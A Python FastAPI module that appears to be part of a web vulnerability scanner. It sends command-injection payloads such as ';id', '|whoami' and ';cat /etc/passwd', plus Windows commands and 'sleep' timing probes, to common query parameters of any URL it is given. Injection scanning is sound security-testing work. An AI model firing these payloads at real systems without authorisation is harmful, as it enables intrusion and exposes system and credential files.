from fastapi import APIRouter
from pydantic import BaseModel
import requests
import uuid
import time

requests.packages.urllib3.disable_warnings()

router = APIRouter(tags=["Command Injection"])

# (payload, output_indicators)  — empty indicators = time-based blind
CMD_PAYLOADS = [
    (";id",                  ["uid=", "gid=", "groups="]),
    ("|id",                  ["uid=", "gid=", "groups="]),
    ("&&id",                 ["uid=", "gid=", "groups="]),
    ("`id`",                 ["uid=", "gid=", "groups="]),
    ("$(id)",                ["uid=", "gid=", "groups="]),
    (";whoami",              ["root", "www-data", "apache", "nginx", "nobody"]),
    ("|whoami",              ["root", "www-data", "apache", "nginx"]),
    (";cat /etc/passwd",     ["root:x:", "daemon:", "bin/bash"]),
    ("|cat /etc/passwd",     ["root:x:", "daemon:"]),
    # Windows
    ("&whoami",              ["nt authority", "system", "administrator"]),
    ("&type C:\\Windows\\System32\\drivers\\etc\\hosts",
                             ["localhost", "127.0.0.1"]),
    # Time-based blind (sleep 5)
    (";sleep 5",             []),
    ("&&sleep 5",            []),
    ("|sleep 5",             []),
    ("& timeout 5",          []),  # Windows
]

CMD_PARAMS = [
    "cmd", "command", "exec", "execute", "ping", "host", "ip",
    "query", "search", "term", "name", "input", "q", "target",
    "domain", "addr", "address", "shell",
]


class CMDInjectRequest(BaseModel):
    url: str


@router.post("/cmdinject")
def cmd_inject_scan(req: CMDInjectRequest):
    scan_id = str(uuid.uuid4())
    findings = []

    for param in CMD_PARAMS:
        for payload, indicators in CMD_PAYLOADS:
            test_url = f"{req.url}?{param}={payload}"
            is_time_based = not indicators
            try:
                start = time.time()
                r = requests.get(test_url, timeout=12, verify=False)
                elapsed = time.time() - start

                if is_time_based:
                    if elapsed >= 4.5:
                        findings.append({
                            "type": "Time-Based Blind Command Injection",
                            "parameter": param,
                            "payload": payload,
                            "elapsed_seconds": round(elapsed, 2),
                            "severity": "Critical",
                        })
                else:
                    hit = next((ind for ind in indicators if ind in r.text), None)
                    if hit:
                        findings.append({
                            "type": "Reflected Command Injection",
                            "parameter": param,
                            "payload": payload,
                            "indicator_matched": hit,
                            "response_snippet": r.text[:400],
                            "severity": "Critical",
                        })
            except Exception:
                pass

    return {
        "scan_id": scan_id,
        "url": req.url,
        "vulnerable": len(findings) > 0,
        "findings": findings,
    }
